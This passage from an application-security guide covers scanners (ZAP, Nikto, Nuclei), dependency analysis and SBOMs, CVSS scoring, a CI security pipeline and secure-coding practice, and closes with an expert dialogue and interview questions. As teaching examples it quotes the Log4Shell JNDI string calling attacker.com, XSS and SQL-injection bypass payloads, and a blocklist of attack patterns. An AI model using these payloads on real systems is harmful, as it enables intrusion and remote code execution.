requests.post(f'{ZAP_API}/JSON/authentication/action/setAuthenticationMethod/', params={
    'apikey': API_KEY,
    'contextId': '1',
    'authMethodName': 'formBasedAuthentication',
    'authMethodConfigParams': 
        'loginUrl=https://staging.myapp.com/api/login'
        '&loginRequestData=username%3D%7B%25username%25%7D%26password%3D%7B%25password%25%7D'
})
```

### Nikto

Nikto is a web server scanner focused on server-level vulnerabilities rather than application logic. Fast, noisy (generates lots of requests), good for quick assessments.

```bash
# Basic scan:
nikto -h https://target.com -ssl -output nikto.html -Format html

# With authentication:
nikto -h https://target.com -id username:password

# Specific plugin modules:
nikto -h https://target.com -Plugins headers,outdated,robots
```

**What Nikto finds:**
- Outdated server software (Apache 2.2.x, nginx 1.8.x, PHP 5.x)
- Dangerous default files: phpinfo.php, test.cgi, test.php, server-status
- Dangerous HTTP methods: TRACE, PUT, DELETE (if not needed)
- Security header absence: HSTS, X-Frame-Options, CSP
- Default credentials on management interfaces
- Directory listing enabled (exposes file structure)
- Backup files: index.php.bak, web.config.old, .DS_Store

### Nuclei - Template-Based Scanning

Nuclei is a modern, high-performance vulnerability scanner using YAML templates. The community has created thousands of templates covering specific CVEs, misconfigurations, and exposed services.

```bash
# Install (Go binary, cross-platform):
go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest

# Update templates regularly (community adds hundreds of new ones weekly):
nuclei -update-templates

# Scan with all templates:
nuclei -u https://target.com -t ~/nuclei-templates/

# Scan for specific CVE:
nuclei -u https://target.com -t cves/2021/CVE-2021-44228.yaml

# High-severity only (fast, focused):
nuclei -u https://target.com -severity high,critical -o results.json -json

# Exposed sensitive files/paths:
nuclei -u https://target.com -t exposures/ -t files/

# Multiple targets:
cat targets.txt | nuclei -severity high,critical -t cves/

# Write custom template for app-specific check:
cat > my-app-auth-check.yaml << 'EOF'
id: admin-api-no-auth
info:
  name: Admin API accessible without authentication
  severity: critical
  tags: auth

requests:
  - method: GET
    path:
      - "{{BaseURL}}/api/admin/users"
      - "{{BaseURL}}/api/v1/admin/dashboard"
    
    matchers-condition: and
    matchers:
      - type: status
        status: [200]
      - type: word
        words: ["email", "username", "password_hash", "admin"]
        condition: or
      - type: word
        words: ["401", "403", "Unauthorized", "Forbidden"]
        negative: true
EOF
nuclei -u https://staging.myapp.com -t my-app-auth-check.yaml
```

### DAST vs SAST - Decision Matrix

```
Feature              SAST                        DAST
================     ==========================  ============================
Source code needed   YES (can't work without it) NO (black-box testing)
When to run          During development (fast!)  Against running application
Typical speed        Minutes                     Hours for full scan
What it finds        Code patterns, data flows   Runtime behavior, config
Business logic       Cannot detect               CAN detect (manual testing)
Authentication tests Cannot properly test        Tests real auth flows
False positive rate  High (20-80%)               Lower (10-30%)
Setup complexity     Low (point at source code)  Medium (handle auth, state)
Best SDLC phase      Dev + PR review             Staging pre-production
Can run on prod?     Yes (reads code, no attack) Only PASSIVE scan in prod!
Coverage             All code paths (incl. dead) Only reachable endpoints

Bottom line: Use BOTH. They're complementary, not alternatives.
SAST finds what DAST misses (unreachable code, unexercised paths).
DAST finds what SAST misses (runtime misconfigs, auth flows, business logic).
```

---

## 5. Software Composition Analysis (SCA)

Modern applications are built primarily on third-party code. A typical Node.js application has 1,000+ npm packages. A Java Spring Boot app has 200+ Maven dependencies. **Your application's security posture equals your code PLUS every dependency's security posture.**

This means you're inheriting the risk of code written by thousands of developers you've never met, maintained (or abandoned) by open-source communities with varying security practices.

### The Library Hall of Shame - Why SCA Matters

**Log4Shell (CVE-2021-44228) - CVSS 10.0 CRITICAL**
- **What**: Remote Code Execution in Apache Log4j 2.x logging library
- **Attack**: Send a specially crafted string in ANY field that gets logged: username, user-agent header, search query, email address. The string `${jndi:ldap://attacker.com/a}` triggers a JNDI lookup that downloads and executes attacker-controlled code.
- **Who was affected**: Practically every Java application that logs anything. Minecraft, Tesla embedded systems, Cisco products, VMware ESXi, Amazon AWS services, Apple iCloud backend, and millions more.
- **Timeline**: Disclosed December 9, 2021. Mass exploitation began within HOURS of public disclosure. Chinese threat actors exploited it before the patch was even available.
- **Lesson**: A single library used for something as innocuous as LOGGING can be a critical attack vector. Transitive dependencies (log4j wasn't in most apps' direct dependencies - it was pulled in by other libraries) are equally dangerous.

**Spring4Shell (CVE-2022-22965) - CVSS 9.8**
- **What**: Remote Code Execution in Spring Framework (the most popular Java web framework)
- **Conditions**: Java 9+, WAR deployed on Tomcat
- **Attack**: Exploit Spring's data binding to write arbitrary content to the Tomcat directory, creating a webshell for persistent access
- **Impact**: Most Spring Boot web applications deployed with Tomcat vulnerable

**Heartbleed (CVE-2014-0160) - OpenSSL**
- **What**: Memory leak in OpenSSL's TLS heartbeat extension
- **Impact**: Read up to 64KB of server memory per request - could leak private TLS keys, session tokens, passwords from memory
- **Silent**: Left NO log entries. Could be exploited completely silently.
- **Scale**: Estimated two-thirds of all HTTPS servers on the internet were vulnerable at disclosure
- **Lesson**: Even foundational security libraries (OpenSSL - the thing that implements HTTPS!) contain critical vulnerabilities

**Colors.js Supply Chain Attack (2022)**
- Developer Marak Squibb deliberately corrupted his own widely-used npm packages (colors.js 1.4.44-liberty-2 and faker.js 6.6.6) by introducing infinite loops
- Motivation: protest against companies using open-source without contributing back
- Impact: Thousands of applications broke in production overnight when they pulled "latest"
- Lesson: Dependency on any single developer's library means that developer has leverage over your production systems. Pin versions. Monitor for unexpected updates.

### SBOM (Software Bill of Materials)

An SBOM is a formal, machine-readable inventory of ALL components in a software product: your code, all direct dependencies, and all transitive dependencies (the dependencies of your dependencies). Think of it like a food ingredient label — complete disclosure of what's inside.

**Why SBOMs are now mandatory:**
- **US Executive Order 14028** (May 2021): All software sold to US federal government must include an SBOM. Since the federal government is a massive software buyer, this effectively extends to many commercial software vendors.
- **EU Cyber Resilience Act** (2024): SBOM requirements for connected devices and software products sold in the EU market.
- **FDA Medical Devices**: SBOM required for software-containing medical devices submitted for FDA clearance.

**SBOM Formats:**
- **SPDX** (Software Package Data Exchange): Linux Foundation standard, ISO/IEC 5962:2021. JSON, XML, or text format.
- **CycloneDX**: OWASP standard. More security-focused, can include vulnerability information directly.

```bash
# Generate SBOM with Syft (by Anchore):
syft myapp:latest -o cyclonedx-json > sbom.cyclonedx.json
syft ./src -o spdx-json > sbom.spdx.json

# In CI/CD pipeline: generate SBOM as build artifact
syft docker:myapp:${GIT_SHA} -o cyclonedx-json=sbom-${GIT_SHA}.json

# Scan SBOM for vulnerabilities with Grype:
grype sbom:sbom.cyclonedx.json
grype sbom:sbom.cyclonedx.json --fail-on high  # Exit 1 if high+ severity found

# Trivy: all-in-one (generate + scan):
trivy image myapp:latest --format cyclonedx --output sbom.json
trivy sbom sbom.json --severity HIGH,CRITICAL
```

**Practical value of SBOM:**
When Log4Shell was disclosed, organizations with SBOMs answered "Are we affected?" in minutes:
```bash
grep -i "log4j" sbom.cyclonedx.json
# Result: Found log4j-core 2.14.1 in 7 services
# Immediate: know exactly which services to patch
```
Without SBOM: manually grep hundreds of build files, deployed JARs, and container images — taking days.

### CVSS v3.1 Scoring - Complete Breakdown

CVSS (Common Vulnerability Scoring System) scores vulnerabilities from 0.0 to 10.0. Understanding scoring enables rational prioritization.

**Base Score Metric Groups:**

```
EXPLOITABILITY METRICS:

Attack Vector (AV):
  Network (N)  = remotely exploitable over internet         [highest risk]
  Adjacent (A) = requires attacker on same network/LAN
  Local (L)    = requires local shell access to system
  Physical (P) = requires physical hardware access          [lowest risk]

Attack Complexity (AC):
  Low (L)  = attacker can exploit reliably, any time, no special conditions
  High (H) = requires specific conditions, less reliable

Privileges Required (PR):
  None (N) = no authentication needed
  Low (L)  = basic user account required
  High (H) = admin/privileged account required

User Interaction (UI):
  None (N)     = attacker acts alone
  Required (R) = victim must take action (click link, open file)

Scope (S):
  Unchanged (U) = impact stays within vulnerable component
  Changed (C)   = impact can reach other components/systems

IMPACT METRICS (each rated None/Low/High):
  Confidentiality (C): Can attacker read sensitive data?
  Integrity (I):       Can attacker modify data or behavior?
  Availability (A):    Can attacker disrupt service?
```

**Real scoring examples:**

```
Log4Shell (CVE-2021-44228):
  AV:Network / AC:Low / PR:None / UI:None / S:Changed / C:High / I:High / A:High
  CVSS Score: 10.0 CRITICAL
  Why 10.0: Remote, trivial to exploit, no auth, no user interaction,
             can pivot to other systems, total CIA impact

Heartbleed (CVE-2014-0160):
  AV:Network / AC:Low / PR:None / UI:None / S:Unchanged / C:High / I:None / A:None
  CVSS Score: 7.5 HIGH
  Why not critical: Only reads memory (no write), can't crash service,
                    stays within OpenSSL component scope

XSS in internal-only admin panel:
  AV:Network / AC:Low / PR:High / UI:Required / S:Changed / C:Low / I:Low / A:None
  CVSS Score: ~4.0 MEDIUM
  Why medium: Requires admin credentials (PR:High) AND admin must click
              malicious link (UI:Required) - hard to exploit in practice
```

**Environmental Score Modifiers:**
- **Temporal Score**: Adjusts base score based on exploit availability (public PoC? patch available?)
- **Environmental Score**: Adjusts for YOUR environment (is this internet-facing? What compensating controls exist?)

Practical prioritization: CVSS base score alone is insufficient. Prioritize: (1) Critical CVSS + internet-facing + exploitable in wild = PATCH NOW. (2) Critical CVSS + internal only + no known exploit = this week. (3) High CVSS + mitigating control in place = track in backlog.

### SCA Tools

```bash
# OWASP Dependency-Check (free, Java/.NET/Python/Ruby/Node.js):
dependency-check --scan ./target --format HTML --out ./reports
dependency-check --scan ./package.json --format JSON --out ./reports
# Checks against NVD (National Vulnerability Database)

# Snyk (SaaS + CLI, developer-friendly):
snyk test                              # Test current project
snyk test --severity-threshold=high    # Only high+
snyk monitor                           # Upload to Snyk dashboard
snyk fix                               # Auto-upgrade vulnerable packages

# Grype (Anchore, fast open-source):
grype dir:./src
grype myapp:latest
grype sbom:sbom.json
grype --fail-on critical myapp:latest  # Exit 1 on critical findings

# Trivy (all-in-one: filesystem, containers, git repos, IaC):
trivy fs ./                             # Filesystem scan
trivy image myapp:latest               # Container scan
trivy repo https://github.com/org/repo # Remote repo scan
trivy image --severity HIGH,CRITICAL myapp:latest
trivy image --exit-code 1 --severity CRITICAL myapp:latest  # CI/CD fail
```

---

## 6. Security Testing in CI/CD

### The Shift-Left Philosophy in Practice

Shift-left means moving security testing earlier (to the left on the development timeline). The principle: the earlier you find a bug, the exponentially cheaper it is to fix.

```
TRADITIONAL (Security at the end):
====================================
Sprint 1-N: Feature Development -----> [SECURITY REVIEW] -> Production
                                               ^
                              Security team finds critical bugs.
                              Ship anyway (deadline) OR delay (cost).
                              Either outcome is bad.

SHIFT-LEFT (Security throughout):
====================================
[Pre-commit]  [PR/Build]  [Staging]    [Production]
      |             |          |              |
  Secrets       SAST         DAST         Monitor
  Hooks         SCA          PenTest      Runtime
  Lint          Container    Integration   SIEM
                Scan         Sec Tests

Cost:  $100     $1,500      $10,000      $1M+
       Catch    Catch       Catch        Don't
       here!    here!       here!        catch here!
```

### Complete Security Pipeline in GitHub Actions

```yaml
name: Security Pipeline
on:
  push:
    branches: [main, develop]
  pull_request:
    branches: [main]

permissions:
  contents: read
  security-events: write  # For SARIF upload to GitHub Security tab

jobs:
  secrets-scan:
    name: Secret Detection
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          fetch-depth: 0  # Full git history for TruffleHog

      - name: TruffleHog Secret Scan
        uses: trufflesecurity/trufflehog@main
        with:
          path: ./
          base: ${{ github.event.repository.default_branch }}
          head: HEAD
          extra_args: --only-verified  # Only report actually-valid secrets

  sast:
    name: Static Analysis
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4

      - name: Semgrep SAST
        uses: returntocorp/semgrep-action@v1
        with:
          config: >-
            p/owasp-top-ten
            p/python
            p/secrets
            p/jwt

      - name: Upload Semgrep SARIF
        uses: github/codeql-action/upload-sarif@v3
        with:
          sarif_file: semgrep.sarif
        if: always()

  sca:
    name: Dependency Scanning
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4

      - name: Run Trivy filesystem scan
        uses: aquasecurity/trivy-action@master
        with:
          scan-type: fs
          scan-ref: .
          format: sarif
          output: trivy-fs-results.sarif
          severity: HIGH,CRITICAL
          exit-code: '1'    # HARD FAIL on critical deps!

      - name: Upload Trivy SARIF
        uses: github/codeql-action/upload-sarif@v3
        with:
          sarif_file: trivy-fs-results.sarif
        if: always()

  container-scan:
    name: Container Image Scan
    runs-on: ubuntu-latest
    needs: [sast, sca]  # Only scan container if code is clean
    steps:
      - uses: actions/checkout@v4

      - name: Build Docker image
        run: docker build -t myapp:${{ github.sha }} .

      - name: Trivy Container Scan
        uses: aquasecurity/trivy-action@master
        with:
          image-ref: myapp:${{ github.sha }}
          format: sarif
          output: trivy-container-results.sarif
          severity: HIGH,CRITICAL
          exit-code: '1'

      - name: Generate SBOM
        run: |
          curl -sSfL https://raw.githubusercontent.com/anchore/syft/main/install.sh | sh -s -- -b /usr/local/bin
          syft myapp:${{ github.sha }} -o cyclonedx-json > sbom.json

      - name: Upload SBOM as artifact
        uses: actions/upload-artifact@v4
        with:
          name: sbom-${{ github.sha }}
          path: sbom.json

  dast:
    name: Dynamic Scanning (Staging)
    runs-on: ubuntu-latest
    if: github.ref == 'refs/heads/main'  # Only on main branch
    needs: [container-scan]
    steps:
      - name: Wait for staging deployment
        run: sleep 60  # Wait for deployment to complete

      - name: ZAP API Scan
        uses: zaproxy/action-api-scan@v0.7.0
        with:
          target: 'https://staging.myapp.com/openapi.json'
          format: openapi
          cmd_options: '-a'

      - name: Upload ZAP Report
        uses: actions/upload-artifact@v4
        with:
          name: zap-report
          path: report_html.html
        if: always()
```

### Hard-Fail vs Soft-Fail - The Right Answer

This is one of the most debated topics in DevSecOps. Here's a nuanced framework:

**Hard-fail (pipeline stops, deployment blocked):**
- ALWAYS hard-fail: secrets detected in code
- ALWAYS hard-fail: critical CVSS 9+ CVEs introduced in THIS PR
- ALWAYS hard-fail: active exploitation in KEV (CISA Known Exploited Vulnerabilities)
- Rationale: these represent imminent risk. Blocking is justified.

**Soft-fail (pipeline continues, alert created):**
- Soft-fail + auto-create-JIRA: high CVSS 7-8 CVEs in new PRs
- Soft-fail: legacy vulnerabilities that existed before the PR
- Soft-fail: medium/low CVEs
- Rationale: don't block velocity for every finding, but ensure tracking

**Anti-patterns to avoid:**
- Hard-fail on everything → developers suppress everything to unblock → security theater
- Soft-fail on everything → nobody fixes optional issues → no improvement
- No expiration on suppressions → all suppressions accumulate → same as having no tool

**The tiered approach that works:**
1. **Pre-commit**: block secrets (hard, immediate feedback, zero friction when no secrets)
2. **PR gate**: fail on new critical/high issues only (introduced in THIS diff)
3. **Legacy backlog**: track existing issues with SLA by severity, don't block PRs
4. **Weekly review**: security champion reviews accumulated findings, escalates aging items
5. **Suppression audit**: any suppression requires JIRA ticket + reason + review

---

## 7. Secure Coding Principles

### Input Validation: Whitelist Always Wins

The fundamental security principle: **never trust any data from outside your application's control.** This includes HTTP request parameters, URL paths, headers, cookies, file contents, database records (which may have been tampered with earlier), API responses, and environment variables.

**Whitelist (allowlist) approach: explicitly define what IS acceptable:**
```python
import re
from typing import Optional

def validate_username(username: str) -> Optional[str]:
    """
    Validate username:
    - 3 to 20 characters
    - Only alphanumeric and underscore
    - Returns cleaned value or None if invalid
    """
    if not isinstance(username, str):
        return None
    pattern = r'^[a-zA-Z0-9_]{3,20}$'
    if re.match(pattern, username):
        return username
    return None

def validate_email(email: str) -> Optional[str]:
    """Validate email format, max 254 chars (RFC 5321)"""
    if not isinstance(email, str) or len(email) > 254:
        return None
    pattern = r'^[a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,}$'
    return email if re.match(pattern, email) else None

def validate_positive_integer(value, max_value: int = 999999) -> Optional[int]:
    """Validate a positive integer within bounds"""
    try:
        n = int(value)
        if 1 <= n <= max_value:
            return n
    except (TypeError, ValueError):
        pass
    return None
```

**Blacklist (blocklist) approach: explicitly define what is NOT acceptable:**
```python
# WRONG: blacklist approach - always bypassable
def is_safe_search_query(query: str) -> bool:
    dangerous_patterns = [
        '<script>', '</script>', 'javascript:', 'onerror=',
        'SELECT', 'DROP', 'INSERT', 'DELETE', "'", '"', '--'
    ]
    for pattern in dangerous_patterns:
        if pattern.lower() in query.lower():
            return False
    return True

# Attack bypass examples:
# '<sCrIpT>' - case variation
# '<scr\x00ipt>' - null byte injection
# 'SeLeCt' - mixed case SQL
# '%3Cscript%3E' - URL encoding (if decoded later)
# '<script>' - Unicode escaping
# '&#60;script&#62;' - HTML entity encoding
# UNION/**/SELECT - comment-based SQL bypass

# Blacklists always have gaps. Whitelists don't.
```

### Output Encoding - Context-Specific XSS Prevention

XSS happens when user-controlled data is embedded in HTML output without encoding. The browser interprets it as code. The fix: **encode output for the context it's being placed in.**

```python
# Python/Jinja2 templates:
# HTML context (inside tags):
{{ user_name }}          # Auto-escaped to HTML entities - SAFE
{{ user_name | safe }}   # Disabled escaping - DANGEROUS

# JavaScript context (inside <script> tags):
var name = "{{ user_name | tojson }}";  # JSON-encode for JS context
# NOT: var name = "{{ user_name }}";   # HTML encoding != JS encoding

# URL context:
<a href="/user/{{ user_id | urlencode }}">Profile</a>
```

```javascript
// JavaScript DOM manipulation:
// WRONG: treats string as HTML, parses and executes tags
element.innerHTML = userInput;
element.outerHTML = userInput;
document.write(userInput);

// RIGHT: treats string as text, no HTML parsing
element.textContent = userInput;
element.innerText = userInput;

// React automatically escapes:
return <div>{userInput}</div>;  // Safe - React escapes automatically
return <div dangerouslySetInnerHTML={{__html: userInput}} />;  // DANGEROUS

// Creating elements safely:
const link = document.createElement('a');
link.textContent = linkText;    // Safe
link.href = sanitizedUrl;       // Must also validate URL scheme
```

### Parameterized Queries - Structural SQL Injection Defense

```python
# VULNERABLE: user input becomes part of SQL syntax
def get_user_by_email(email: str):
    query = f"SELECT * FROM users WHERE email = '{email}'"
    # Attack: email = "' OR '1'='1' --"
    # Result: "SELECT * FROM users WHERE email = '' OR '1'='1' --'"
    # Returns ALL users! Complete auth bypass!
    return db.execute(query)

# VULNERABLE (slightly different form):
query = "SELECT * FROM users WHERE email = '" + email + "'"

# SECURE: parameterized queries (also called prepared statements)
def get_user_by_email(email: str):
    # User input is NEVER interpreted as SQL syntax
    # It's treated as a data value by the database driver
    return db.execute(
        "SELECT * FROM users WHERE email = %s",
        (email,)  # Tuple of parameters, safely bound
    )

# SECURE (SQLAlchemy ORM - automatic parameterization):
user = session.query(User).filter(User.email == email).first()

# SECURE (Django ORM):
user = User.objects.filter(email=email).first()
```

Why parameterized queries work: the SQL statement structure is compiled FIRST, then user data is bound as a parameter. The database engine never re-parses the statement with user data. User input cannot change the query structure - it's always treated as a string value, never as SQL keywords.

### Defense in Depth - Never Rely on a Single Control

Security layers should be independent so that failure of one doesn't cause total compromise.

```
SINGLE CONTROL (fragile):
===========================
[User] -> [WAF: blocks SQLi patterns] -> [App: no parameterization] -> [DB]
              ^
If WAF bypassed (obfuscated payload) -> SQLi succeeds

DEFENSE IN DEPTH (resilient):
================================
[User] -> [WAF] -> [Input Validation] -> [Parameterized Query] -> [DB: read-only user]
   |         |              |                      |                        |
If WAF     If WAF +     If WAF +           Even if all above          If SQLi extracts
bypassed:  validation   input val          bypassed: parameterization  data: read-only
           catches it   catches it         PREVENTS SQL syntax change  user can't DELETE

Attacker must defeat ALL four layers to cause maximum damage.
Probability: 0.6 * 0.3 * 0.2 * 0.1 = 0.0036 (0.36%)
vs single layer: 0.6 (60%)
```

### OWASP Top 10 2021 - Code-Level Mitigations

| # | Name | Key Code-Level Mitigation |
|---|------|--------------------------|
| A01 | Broken Access Control | Authorization check on EVERY request, deny by default, verify object ownership |
| A02 | Cryptographic Failures | TLS 1.2+, AES-256-GCM, Argon2id passwords, key management via vault |
| A03 | Injection | Parameterized queries, input whitelist validation, output encoding |
| A04 | Insecure Design | Threat modeling, abuse cases, secure design patterns |
| A05 | Security Misconfiguration | Disable defaults, remove sample files, strict error handling |
| A06 | Vulnerable Components | SCA tools, SBOM, patch management SLA |
| A07 | Auth & Session Failures | MFA, regenerate session post-auth, short timeouts, secure cookie flags |
| A08 | Software Integrity Failures | Code signing, verify checksums, CI/CD pipeline security |
| A09 | Logging & Monitoring | Log all auth events, structured JSON logs, SIEM alerts on anomalies |
| A10 | SSRF | Server-side URL allowlist, block metadata endpoints, parse URLs explicitly |

---

## Expert Discussion: Alex & Jordan

*Alex is a pragmatic senior developer skeptical of security requirements that slow teams down. Jordan is an AppSec engineer who has personally investigated multiple production breaches.*

---

**Alex:** Jordan, I need to be honest. Threat modeling feels like documentation theater. I've sat through sessions where we drew diagrams for 4 hours and produced a Word document nobody ever looked at again. Is this actually useful, or is it just something security consultants sell?

**Jordan:** That experience you're describing is unfortunately common - and it represents bad threat modeling, not threat modeling itself. The 4-hour DFD marathon that produces a shelved artifact is a failure mode, not the goal. When I do threat modeling effectively, it's a 30-minute focused conversation during sprint planning. I ask: "What's the worst thing that can go wrong with this feature?" and "How would we detect that?" The output is a few JIRA tickets with security requirements, not a novel. That's actionable and direct.

**Alex:** Okay, but does it actually prevent vulnerabilities that you wouldn't have caught in code review?

**Jordan:** Absolutely, yes - and for a specific class of vulnerabilities that code review CANNOT catch: design flaws. I had a case where a team was building a password reset feature. In code review, the implementation was clean - no SQLi, no XSS, proper hashing. But the design had a 6-digit OTP sent via email, valid for 10 minutes, with no rate limiting on the verification endpoint. That's 10 million possible codes in 10 minutes from anywhere on the internet. Code review found zero issues. A 15-minute threat modeling conversation - "what if someone just tries all possible codes?" - would have caught a critical authentication bypass before a line was written. Instagram had this exact bug in 2019 and it was exploited.

**Alex:** That's a fair point on design flaws. Let me shift to SAST. We deployed SonarQube across all our repos. Within a month, developers were ignoring all alerts. 80% false positives. Alert fatigue is real. At what point does a noisy security tool become counterproductive?

**Jordan:** It becomes counterproductive immediately when you deploy it at maximum sensitivity without tuning. You've described the single most common failure mode in enterprise security tool deployment. And you're right that a tool developers ignore is WORSE than no tool - it trains them that security alerts are noise, and they'll ignore future tools with that conditioning. But the answer isn't "don't use SAST" - it's "tune before you enforce." Start with only ERROR-level, high-confidence findings. Suppress known framework patterns. Get to below 20% false positives before making it a gate. I've taken teams from 80% FP to under 15% with 3 weeks of tuning.

**Alex:** How do you tune it without just suppressing your way to zero findings?

**Jordan:** Great question. Suppression has to be auditable and accountable. My rule: every suppression comment MUST include (1) a reason why this is a false positive, (2) a JIRA ticket number tracking it, and (3) be reviewed by the security champion quarterly. If you suppress 50 findings with "FP", that's noise. If you suppress 50 findings with "FP - Spring Security handles CSRF validation at framework level, this is configuration not vulnerability - JIRA-4521", that's institutional knowledge. And a weekly suppression report shows: which team has the most suppressions? Are suppressions aging without review? That's your signal that something needs attention.

**Alex:** On SCA: we have 120 open CVEs in our dependency tree. Security team says fix them all. Half are in test-only dependencies that never touch production. How do I prioritize this rationally?

**Jordan:** The 120 number alone means nothing for prioritization. Apply this filter in order: First, is the vulnerable package actually in the production runtime? If it's test-only (pytest, jest, eslint-plugin-security), de-prioritize heavily - it never runs in prod. Second, is this CVE actively exploited in the wild? CISA's KEV (Known Exploited Vulnerabilities) catalog is your source of truth here. A CVE in KEV with your package = treat as Critical regardless of CVSS base score. Third, is there a PoC or weaponized exploit available? Exploits available on Exploit-DB or Metasploit dramatically increase real-world risk. Fourth, what's the upgrade cost? If upgrading from lodash 4.17.11 to 4.17.21 is a one-line change with no breaking changes, just do it. If it requires a major version upgrade with API changes, factor in that cost.

**Alex:** What about transitive dependencies? We didn't choose them - they came in as dependencies of dependencies. Half our CVEs are in packages we didn't even know we were using.

**Jordan:** This is exactly the SBOM problem, and it's why SBOMs went from "nice to have" to legally required in some sectors. The answer is: generate an SBOM at build time that includes ALL packages, direct and transitive. Grype, Trivy, and Syft all resolve the full dependency tree. When Log4Shell was disclosed, organizations with SBOMs answered "are we affected?" in 30 seconds: `grep "log4j" sbom.json`. Organizations without SBOMs spent 3 days manually searching JARs in all their deployed containers. The SBOM pays for itself the first time you need to respond to a zero-day.

**Alex:** Let's talk about CI/CD gates. We tried failing builds on critical SAST findings. Developers started adding `// nosemgrep` everywhere to unblock their PRs. We went from 50 open vulnerabilities to 0 - because everything got suppressed. We actually made security worse.

**Jordan:** What you've described is a governance failure, not a tool failure. The suppression mechanism is necessary - not every finding IS a vulnerability - but without governance, it becomes an escape hatch. The fix: suppressions require explanation AND ticket AND approval. Automated check: any nosemgrep comment without a linked JIRA ticket fails the build. Periodic audit: security champion reviews all suppressions monthly and can "un-suppress" illegitimate ones. And critically: a new suppression without explanation should fail the same as a new vulnerability. Make the right thing (fix) easier than the wrong thing (suppress).

**Alex:** What about the broader cultural challenge? How do you get developers to actually care about security when there's constant deadline pressure?

**Jordan:** Shame and gatekeeping don't work. I've tried both. What works: make developers the heroes, not the suspects. When someone finds and fixes a security vulnerability in code review, recognize that publicly - Slack channel, all-hands mention. "Alex found and fixed a potential SQL injection in the user search endpoint." That builds security-positive culture. Second: share breach stories in context. When Heartbleed happened, I showed our team "here's exactly what a Heartbleed exploit looks like against a server like ours." Concrete consequences make abstract threats real. Third: give developers ownership rather than oversight. Security team provides tools, training, and consultation - not inspection and rejection.

**Alex:** Should every team be doing manual penetration testing? Feels like something only companies with big security budgets do.

**Jordan:** Penetration testing scales with budget and risk. A 5-person startup can use Nuclei and ZAP for automated coverage - that's essentially free and provides meaningful assurance. A 50-person company should budget $10K-$30K for annual external penetration testing, focused on their highest-risk systems. A 500-person company with customer PII needs continuous red team operations. The question isn't "can we afford penetration testing" - it's "can we afford not to know our attack surface?" The cost of NOT testing is funded by your first breach.

**Alex:** On the topic of developer experience: there's a tension between comprehensive security scanning and keeping build times fast. Our security pipeline adds 15 minutes to every PR. Developers are routing around it by rebasing without triggering CI.

**Jordan:** 15 minutes for a security pipeline is too long, and you're right that it's creating incentives to bypass. Target: 3-5 minutes for the security gates in the PR pipeline. Achieve this by: running SAST and SCA in parallel (they're independent), using incremental scanning (only scan changed files in the diff, not the entire codebase), and using cached dependency databases (Trivy and Grype cache CVE databases locally). Move DAST completely out of the PR pipeline - run it asynchronously against staging, report results in Slack/JIRA rather than blocking PR merge. Container scanning can also be async - build the image on merge to main, scan in staging before prod. Fast PR checks = developer compliance. Slow PR checks = workarounds.

**Alex:** Last one: we have a backlog of 200 security tickets. Leadership sees security as a cost center and keeps deprioritizing them. How do I make the case?

**Jordan:** Translate technical risk into business language. "200 security tickets" means nothing to a CFO. "Unmitigated SQL injection in the customer search API has 60% probability of exploitation in the next 12 months based on industry threat data. If exploited: likely exposure of 200,000 customer records, $6M GDPR fine maximum, $300K incident response cost, estimated 5% customer churn = $2M ARR impact. Total expected loss: $8.3M. Fix cost: 2-week sprint, $25K fully-loaded. Risk-adjusted ROI: 332:1." That's a business conversation, not a technical one. Frame every security investment as risk reduction with a number attached.

---

## Top 10 SSDLC/AppSec Interview Questions

### 1. What is threat modeling and walk me through a STRIDE analysis of a login system?

Threat modeling is the structured, proactive process of identifying and addressing security threats during the design phase, before code is written. It answers four questions: What are we building? What can go wrong? What will we do about it? Did we do a good enough job? The key insight is that threats identified at design cost almost nothing to fix, while the same threats discovered in production cost thousands to millions of dollars to remediate.

For a login system (username + password + session management + database + audit logging), STRIDE analysis:

**Spoofing**: Can an attacker impersonate a legitimate user? Threats: credential stuffing using breached passwords from RockYou/COMB database (attackers try passwords from other breached sites on yours, counting on password reuse), session fixation (attacker sets a known session ID before victim authenticates, gaining access to the authenticated session), and session hijacking via XSS or network sniffing. Mitigations: MFA, regenerate session ID after login, HTTPS with Secure cookie flag, FIDO2 passkeys for phishing resistance.

**Tampering**: Can data be modified? Threats: SQL injection in login fields (classic `' OR '1'='1` bypass), MITM over HTTP to intercept or modify credentials, unsigned cookie containing user role that attacker changes from "user" to "admin". Mitigations: parameterized queries, HTTPS everywhere, signed and encrypted session tokens.

**Repudiation**: Can actions be denied? If there are no audit logs, users can deny actions and security incidents can't be investigated. Mitigations: immutable, append-only logs of all authentication events (login success/failure, logout, password change) with timestamps, source IPs, and user IDs.

**Information Disclosure**: Different error messages for "username not found" vs "wrong password" enables username enumeration. Stack traces in error responses reveal database names, file paths, framework versions. Plaintext or MD5 password storage exposes all passwords if database is breached. Mitigations: identical error messages for both invalid username and wrong password, server-side logging only, Argon2id for password storage.

**Denial of Service**: No rate limiting on login endpoint enables flooding. Account lockout implemented naively can itself be weaponized to lock out all accounts. Mitigations: rate limiting per IP with exponential backoff, CAPTCHA after N failures, DDoS protection, balance bcrypt work factor.

**Elevation of Privilege**: Post-authentication IDOR: changing user_id=123 in a URL to user_id=124 to access another user's data. Missing admin role check on admin endpoints despite authentication passing. Mitigations: authorization check (ownership verification) on every request, deny by default, separate role check for privileged endpoints.

Tools for practical threat modeling: OWASP Threat Dragon (free, browser-based, git-integrated), Microsoft Threat Modeling Tool (free), IriusRisk (enterprise, JIRA integration). Output should be JIRA tickets for security requirements and test cases, not just documentation.

---

### 2. Explain the difference between SAST, DAST, and SCA — when would you use each?

SAST, DAST, and SCA are three distinct security testing approaches that cover different aspects of application security. Using all three together provides defense-in-depth for testing.

